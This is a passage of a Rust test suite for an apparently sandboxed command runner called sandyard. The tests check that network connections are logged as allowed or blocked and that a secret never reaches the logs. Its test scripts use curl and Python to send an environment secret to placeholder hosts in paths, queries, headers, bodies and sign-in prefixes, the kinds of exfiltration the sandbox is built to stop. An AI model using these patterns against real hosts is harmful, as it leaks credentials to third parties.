        let path = entry.unwrap().path();
        let kind = path.symlink_metadata().unwrap();
        if kind.is_dir() {
            found.extend(files_with_the_secret(&path));
        } else if kind.is_file() {
            let mut bytes = Vec::new();
            fs::File::open(&path)
                .unwrap()
                .read_to_end(&mut bytes)
                .unwrap();
            if bytes.windows(SECRET.len()).any(|w| w == SECRET.as_bytes()) {
                found.push(path);
            }
        }
    }
    found
}

/// The forms of a sign-in before a name, and the names. The last one is what Python itself sends.
const SIGN_INS: &str = r#"
import urllib.request
secret = os.environ['SECRET']
for name in [f'{secret}@one.example', f'user:{secret}@two.example', f'me@{secret}@three.example',
             f'me%40{secret}@four.example', f'{secret}%40five.example']:
    ask(name)
for url in [f'https://{secret}@six.example/', f'http://{secret}@plain.example/']:
    try: urllib.request.urlopen(url, timeout=10)
    except OSError: pass
"#;

/// The secret is everywhere: in a variable, in the words of the command, in the path, the query,
/// a header and the body of plain and of encrypted requests, and as a sign-in before the name.
fn run_with_a_secret(lab: &Lab, servers: &[&str]) -> Vec<LogEvent> {
    let ask = "-sk --max-time 10 -H \"X-Secret: $SECRET\" -d \"$SECRET\"";
    let mut script = format!(
        "export SECRET={SECRET}; echo $SECRET > file
         curl {ask} \"http://plain.example/$SECRET?q=$SECRET\"
         curl {ask} \"https://forbidden.example/$SECRET?q=$SECRET\"
         python3 -I -c \"{ASK}{SIGN_INS}\" || exit 8
         n=0; until grep -q six.example /run/sandyard/blocked; do
             n=$((n+1)); [ $n -lt 200 ] || exit 7; sleep 0.05; done
         cp /run/sandyard/blocked for-the-agent\n"
    );
    for server in servers {
        script += &format!("curl {ask} \"https://{server}/$SECRET?q=$SECRET\" || exit 9\n");
    }
    let mut plan = lab.plan(&(script + "exit 5"));
    plan.servers = servers.iter().map(|s| s.to_string()).collect();
    let mut run = lab.start(&plan);
    let end = run.finished();
    assert_eq!(end.exit_code, Some(5), "{}", run.err());
    assert_eq!(end.nono_audit, NonoAuditStatus::Intact);
    let events = run.events();
    println!("{events:#?}");

    let logs = lab.paths().logs_dir;
    assert!(files_with_the_secret(&logs).is_empty());
    assert_eq!(end.log_path, Some(logs.join(format!("{}.jsonl", run.name))));
    // The control: the same search finds the secret in the copy of the yard.
    let copies = files_with_the_secret(&lab.paths().yards_dir);
    assert!(copies.iter().any(|p| p.ends_with("file")), "{copies:?}");
    let for_the_agent = |p: &PathBuf| p.ends_with("for-the-agent");
    assert!(!copies.iter().any(for_the_agent), "{copies:?}");
    let text = lab
        .sandyard()
        .args(["log", "--run", &run.name])
        .output()
        .unwrap();
    let text = String::from_utf8(text.stdout).unwrap();
    assert!(
        text.contains("sandyard allow forbidden.example\n"),
        "{text}"
    );
    // The owner sees the names at all places, and the secret at none.
    for text in [text, run.err(), format!("{:?}", end.blocked_hints)] {
        for name in ["one", "two", "three", "four", "five", "six"] {
            assert!(
                text.contains(&format!("sandyard allow {name}.example")),
                "{text}"
            );
        }
        assert!(!text.contains(SECRET), "{text}");
    }
    // Nobody but the owner can read the log, and the yard has no name for it.
    assert_eq!(fs::metadata(&logs).unwrap().mode() & 0o777, 0o700);
    events
}

fn decided(events: &[LogEvent], by: EventSource, name: &str, what: ConnectionDecision) -> bool {
    events.iter().any(|event| {
        matches!(event, LogEvent::Connection { source, host, decision, .. }
            if *source == by && host == name && *decision == what)
    })
}

#[test]
fn a_run_logs_what_nono_blocked_and_no_secret() {
    let Some(lab) = Lab::new() else { return };
    let events = run_with_a_secret(&lab, &[]);
    let blocked = ConnectionDecision::Blocked;
    // The filter has never seen this name.
    assert!(decided(
        &events,
        EventSource::Nono,
        "forbidden.example",
        blocked
    ));
    assert!(!decided(
        &events,
        EventSource::Filter,
        "forbidden.example",
        blocked
    ));
}

#[test]
fn a_run_logs_an_allowed_and_a_blocked_connection_and_no_secret() {
    let Some(lab) = Lab::new() else { return };
    if !outside() {
        return;
    }
    let events = run_with_a_secret(&lab, &["shop.example"]);
    let (allowed, blocked) = (ConnectionDecision::Allowed, ConnectionDecision::Blocked);
    assert!(decided(
        &events,
        EventSource::Filter,
        "shop.example",
        allowed
    ));
    assert!(decided(
        &events,
        EventSource::Nono,
        "forbidden.example",
        blocked
    ));
    let reached = |event: &LogEvent| {
        matches!(event, LogEvent::Connection { source: EventSource::Filter, host, count: 1,
            address: Some(_), bytes_sent: 100.., bytes_received: 100.., .. } if host == "shop.example")
    };
    assert!(events.iter().any(reached));
}

#[test]
fn the_log_of_a_refused_start_says_why() {
    let Some(lab) = Lab::new() else { return };
    let mut plan = lab.plan("echo machine github.com > /home/yard/.netrc");
    lab.start(&plan).finished();
    plan.yard = Some(lab.yards()[0].clone());
    // The second one fails after the order to stop, which is the cause.
    for (number, fail, code) in [(1, "", "github-login-found"), (2, "stop Copy", "stopped")] {
        lab.fail(fail);
        plan.run = format!("{}-{number}", plan.run);
        let mut run = lab.start(&plan);
        assert_eq!(run.refused().code, code);
        let text = lab.sandyard().args(["log", "--run", &run.name]).output();
        let text = String::from_utf8(text.unwrap().stdout).unwrap();
        println!("{text}");
        let last = format!("  end    The start was refused: {code}. The command has not run.\n");
        assert!(text.ends_with(&last), "{text}");
        assert!(!text.contains(".netrc") && !text.contains("no last line"));
        assert_eq!(run.events().len(), 2);
    }
}

/// The supervisor reads the record of nono ten times in a second. So it sleeps here, while a
/// name is blocked and nono is killed. Only its last look at the record can find the name.
#[test]
fn the_last_blocked_name_is_logged_and_shown_when_nono_is_killed() {
    let Some(lab) = Lab::new() else { return };
    let script = "echo ready; until [ -e go ]; do sleep 0.02; done
        curl -s --max-time 20 https://last.example/; echo > asked; sleep 600";
    let mut run = lab.start(&lab.plan(script));
    run.says("ready");
    let supervisor = run.process("internal-supervisor").to_string();
    let signal = |name: &str| {
        let sent = Command::new("/usr/bin/kill")
            .args([name, &supervisor])
            .status();
        assert!(sent.unwrap().success());
    };
    signal("-STOP");
    let yard = lab.paths().yards_dir.join(&lab.yards()[0]);
    let mut copies = names(&yard).into_iter().map(|name| yard.join(name));
    let copy = copies.find(|path| path.join("file").exists()).unwrap();
    fs::write(copy.join("go"), "").unwrap();
    until("the name is blocked", GONE, || copy.join("asked").exists());
    assert!(!run.err().contains("last.example"), "it was not asleep");
    kill(run.process("nono"));
    until("the wall has ended", GONE, || {
        let all = run.processes();
        !all.iter().any(|(_, line)| line.contains("bwrap "))
    });
    signal("-CONT");

    let end = run.finished();
    assert_eq!(end.reason, EndReason::NonoDied);
    let blocked = ConnectionDecision::Blocked;
    let events = run.events();
    assert!(decided(&events, EventSource::Nono, "last.example", blocked));
    let command = "sandyard allow last.example";
    assert_eq!(end.blocked_hints[0].allow_command, command);
    assert!(run.err().contains(command), "{}", run.err());
}
